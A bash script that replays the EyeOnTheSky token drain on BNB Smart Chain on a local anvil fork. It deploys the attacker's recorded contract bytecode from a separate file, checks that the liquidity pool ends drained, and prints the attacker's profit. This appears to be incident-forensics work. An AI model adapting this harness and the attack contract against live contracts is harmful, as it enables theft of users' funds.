#!/usr/bin/env bash
# Faithful, cheatcode-free replay of the EyeOnTheSky (EOS) drain.
#
# - Forked BSC state at block 13_651_0889 (= attack block 13_651_0891 - 2).
#   Every account touched by the attack has the same state at 13_651_0889 and
#   at the attack's parent block 13_651_0890.
# - The attacker's exact creation code (evidence/initcode.hex) is sent as a
#   real legacy transaction. The payout address is a constructor argument, so
#   the loot is credited to the real attacker (0x0afCc...) even though the
#   replay is deployed by an unrelated, throwaway EOA that only pays gas.
# - No cheatcodes, no impersonation, no state override: anvil + signed txs.
#
# Requires: anvil, cast, python3.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

RPC_URL="${BSC_RPC_URL:-https://bsc-mainnet.public.blastapi.io}"
FORK_BLOCK="${FORK_BLOCK:-136510889}"
PORT="${ANVIL_PORT:-8599}"
RPC="http://127.0.0.1:${PORT}"

ATTACKER=0x0afCc6720f438907Ca3bEfc24df9036984AE7311
EOS=0x6B9Fb752ac6b37C20E975B2f5fFB38806Be16a7E
PAIR=0x8835E92544313ABdBd80d3Fcd09239c7ddFC4b36
WBNB=0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c
HELPER=0xC716052513EE76914F63d1cB983C881b6f6090a7

GAS_PRICE=100000000          # 0.1 gwei, the attack transaction's gas price
GAS_LIMIT=2076039            # the attack transaction's gas limit
HISTORICAL_GAS_USED=1567245  # from evidence/attack_receipt.json

# Works both in the working repo (script/ + evidence/) and in the flat Cloud
# layout (script and initcode.hex side by side).
find_initcode() {
    for candidate in "$SCRIPT_DIR/initcode.hex" \
                     "$SCRIPT_DIR/evidence/initcode.hex" \
                     "$SCRIPT_DIR/../evidence/initcode.hex"; do
        if [ -f "$candidate" ]; then
            printf '%s\n' "$candidate"
            return 0
        fi
    done
    return 1
}
INITCODE_FILE="$(find_initcode)" || { echo "initcode.hex not found" >&2; exit 1; }
INITCODE="$(cat "$INITCODE_FILE")"
DEV_PK=0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 # anvil account #0, gas only

command -v anvil >/dev/null || { echo "anvil not found in PATH" >&2; exit 1; }
command -v cast >/dev/null || { echo "cast not found in PATH" >&2; exit 1; }
command -v python3 >/dev/null || { echo "python3 not found in PATH" >&2; exit 1; }

LOGFILE="$(mktemp -t anvil-eyeonthesky.XXXXXX.log)"
ANVIL_PID=""
cleanup() {
    if [ -n "$ANVIL_PID" ]; then
        kill "$ANVIL_PID" 2>/dev/null || true
        wait "$ANVIL_PID" 2>/dev/null || true
    fi
    rm -f "$LOGFILE"
}
trap cleanup EXIT INT TERM

anvil --fork-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" --chain-id 56 \
    --port "$PORT" --base-fee 0 --silent >"$LOGFILE" 2>&1 &
ANVIL_PID=$!

for _ in $(seq 1 90); do
    cast block-number --rpc-url "$RPC" >/dev/null 2>&1 && break
    sleep 1
done
if ! cast block-number --rpc-url "$RPC" >/dev/null 2>&1; then
    echo "anvil failed to start; log:" >&2
    cat "$LOGFILE" >&2
    exit 1
fi

u256() { cast call "$1" "$2" "${@:3}" --rpc-url "$RPC" | awk '{print $1}'; }
balance() { cast balance "$1" --rpc-url "$RPC"; }

# Throwaway deployer: fresh key, funded with a real transfer from anvil's
# prefunded account. It never receives exploit proceeds; only pays gas.
read -r SENDER SENDER_PK <<<"$(cast wallet new --json | python3 -c '
import json, sys
d = json.load(sys.stdin)["data"][0]
print(d["address"], d["private_key"])
')"
cast send --private-key "$DEV_PK" --rpc-url "$RPC" --value 0.01ether "$SENDER" >/dev/null

read -r B_SUPPLY <<<"$(u256 "$EOS" 'totalSupply()(uint256)')"
read -r B_R0 B_R1 _B_TS <<<"$(u256 "$PAIR" 'getReserves()(uint112,uint112,uint32)' | paste -sd' ' -)"
read -r B_PAIR_EOS <<<"$(u256 "$EOS" 'balanceOf(address)(uint256)' "$PAIR")"
read -r B_PAIR_WBNB <<<"$(u256 "$WBNB" 'balanceOf(address)(uint256)' "$PAIR")"
read -r B_ATT_BNB <<<"$(balance "$ATTACKER")"
read -r B_ATT_WBNB <<<"$(u256 "$WBNB" 'balanceOf(address)(uint256)' "$ATTACKER")"
read -r B_HELPER_EOS <<<"$(u256 "$EOS" 'balanceOf(address)(uint256)' "$HELPER")"
read -r B_SENDER_BNB <<<"$(balance "$SENDER")"

# The attack transaction: exact input, legacy type, same gas parameters.
TX_OUT="$(cast send --legacy --private-key "$SENDER_PK" --rpc-url "$RPC" \
    --gas-limit "$GAS_LIMIT" --gas-price "$GAS_PRICE" --create "$INITCODE")"
TX_HASH="$(printf '%s\n' "$TX_OUT" | awk -F'  +' 'tolower($1)=="transactionhash"{print $2}')"
[ -n "$TX_HASH" ] || { echo "could not read tx hash:" >&2; printf '%s\n' "$TX_OUT" >&2; exit 1; }

RECEIPT="$(cast receipt --json "$TX_HASH" --rpc-url "$RPC")"

read -r TX_STATUS TX_GAS TX_LOGS CREATED <<<"$(printf '%s' "$RECEIPT" | python3 -c '
import json, sys
r = json.load(sys.stdin)
print(int(r["status"], 16), int(r["gasUsed"], 16), len(r["logs"]), r["contractAddress"])
')"
CODE_LEN=$(($(cast code "$CREATED" --rpc-url "$RPC" | wc -c) - 3))

read -r A_SUPPLY <<<"$(u256 "$EOS" 'totalSupply()(uint256)')"
read -r A_R0 A_R1 _A_TS <<<"$(u256 "$PAIR" 'getReserves()(uint112,uint112,uint32)' | paste -sd' ' -)"
read -r A_PAIR_EOS <<<"$(u256 "$EOS" 'balanceOf(address)(uint256)' "$PAIR")"
read -r A_PAIR_WBNB <<<"$(u256 "$WBNB" 'balanceOf(address)(uint256)' "$PAIR")"
read -r A_ATT_BNB <<<"$(balance "$ATTACKER")"
read -r A_ATT_WBNB <<<"$(u256 "$WBNB" 'balanceOf(address)(uint256)' "$ATTACKER")"
read -r A_HELPER_EOS <<<"$(u256 "$EOS" 'balanceOf(address)(uint256)' "$HELPER")"
read -r A_SENDER_BNB <<<"$(balance "$SENDER")"

B_SUPPLY="$B_SUPPLY" A_SUPPLY="$A_SUPPLY" \
B_R0="$B_R0" B_R1="$B_R1" A_R0="$A_R0" A_R1="$A_R1" \
B_PAIR_EOS="$B_PAIR_EOS" A_PAIR_EOS="$A_PAIR_EOS" \
B_PAIR_WBNB="$B_PAIR_WBNB" A_PAIR_WBNB="$A_PAIR_WBNB" \
B_ATT_BNB="$B_ATT_BNB" A_ATT_BNB="$A_ATT_BNB" \
B_ATT_WBNB="$B_ATT_WBNB" A_ATT_WBNB="$A_ATT_WBNB" \
B_HELPER_EOS="$B_HELPER_EOS" A_HELPER_EOS="$A_HELPER_EOS" \
B_SENDER_BNB="$B_SENDER_BNB" A_SENDER_BNB="$A_SENDER_BNB" \
TX_STATUS="$TX_STATUS" TX_GAS="$TX_GAS" TX_LOGS="$TX_LOGS" CODE_LEN="$CODE_LEN" \
TX_HASH="$TX_HASH" CREATED="$CREATED" SENDER="$SENDER" ATTACKER="$ATTACKER" \
HISTORICAL_GAS_USED="$HISTORICAL_GAS_USED" GAS_PRICE="$GAS_PRICE" \
python3 <<'PY'
import os
from decimal import Decimal

e = os.environ
u = lambda k: int(e[k])
L = lambda k: e[k]

LOOT = 124_702_548_070_145_220_571
HIST_GAS = u("HISTORICAL_GAS_USED")
GAS_PRICE = u("GAS_PRICE")
FEE = HIST_GAS * GAS_PRICE

# Pre-state and post-state must match the historical receipt/trace.
assert int(e["TX_STATUS"]) == 1, "transaction reverted"
assert int(e["TX_LOGS"]) == 13, "expected 13 logs"
assert int(e["CODE_LEN"]) == 0, "attack contract did not self-destruct"
assert u("B_SUPPLY") == 700_000 * 10**18, "unexpected pre-state supply"
assert (u("B_R0"), u("B_R1")) == (681_556_431_511_614_227_095_644,
                                  124_702_548_070_145_220_572), "unexpected pre-state reserves"
assert u("B_ATT_BNB") == 98_400_580_700_000_000, "unexpected pre-state attacker balance"
assert u("A_ATT_BNB") - u("B_ATT_BNB") == LOOT, "attacker did not receive the loot"
assert u("A_SUPPLY") == 7_150_319_318_056_587_352_799, "unexpected post-burn supply"
assert (u("A_R0"), u("A_R1")) == (6_821_335_301_070_826_993_102, 1), "unexpected post reserves"
assert u("A_PAIR_WBNB") == 1, "pair WBNB balance not drained"

def bnb(wei):
    return f"{Decimal(wei) / Decimal(10**18):.18f}"

rows = [
    ("EOS totalSupply", u("B_SUPPLY"), u("A_SUPPLY")),
    ("pair reserve0 (EOS)", u("B_R0"), u("A_R0")),
    ("pair reserve1 (WBNB)", u("B_R1"), u("A_R1")),
    ("pair EOS balanceOf", u("B_PAIR_EOS"), u("A_PAIR_EOS")),
    ("pair WBNB balanceOf", u("B_PAIR_WBNB"), u("A_PAIR_WBNB")),
    ("attacker EOA BNB (wei)", u("B_ATT_BNB"), u("A_ATT_BNB")),
    ("attacker EOA WBNB", u("B_ATT_WBNB"), u("A_ATT_WBNB")),
    ("helper EOS (dust)", u("B_HELPER_EOS"), u("A_HELPER_EOS")),
]
w = max(len(r[0]) for r in rows) + 2

print("=== STATE (fork block 136510889 = attack block 136510891 - 2)")
print(f"{'':<{w}}{'BEFORE':>32}{'AFTER':>32}")
for name, before, after in rows:
    print(f"{name:<{w}}{before:>32}{after:>32}")

print()
print(f"tx            {L('TX_HASH')}")
print(f"deployer      {L('SENDER')} (throwaway gas payer, not the attacker)")
print(f"contract      {L('CREATED')} (self-destructed, code empty)")
print(f"status        success    type 0    gasUsed {int(e['TX_GAS'])}    logs {e['TX_LOGS']}")
print(f"payout        loot credited to {L('ATTACKER')}; it is a constructor argument")
print()
print("=== ATTACKER ECONOMICS")
print(f"loot received            {LOOT:>26} wei  {bnb(LOOT)} BNB")
print(f"gas paid (historical)    {FEE:>26} wei  {bnb(FEE)} BNB  ({HIST_GAS} x 0.1 gwei)")
print(f"NET GAIN                 {LOOT - FEE:>26} wei  {bnb(LOOT - FEE)} BNB")
print(f"attacker final balance   {u('B_ATT_BNB') - FEE + LOOT:>26} wei  "
      f"{bnb(u('B_ATT_BNB') - FEE + LOOT)} BNB  (before - gas + loot)")
print(f"local gas overhead       {int(e['TX_GAS']) - HIST_GAS:>26} gas"
      "  (payout EOA is cold here; it was tx.origin on-chain, hence warm)")
print(f"deployer gas paid        {u('B_SENDER_BNB') - u('A_SENDER_BNB'):>26} wei")
print()
print("flashloan: none - no lending protocol is called, no debt is created or")
print("repaid; the attacker's only capital is gas. The burn uses a pre-existing")
print("0.066 EOS dust balance in the helper account.")
PY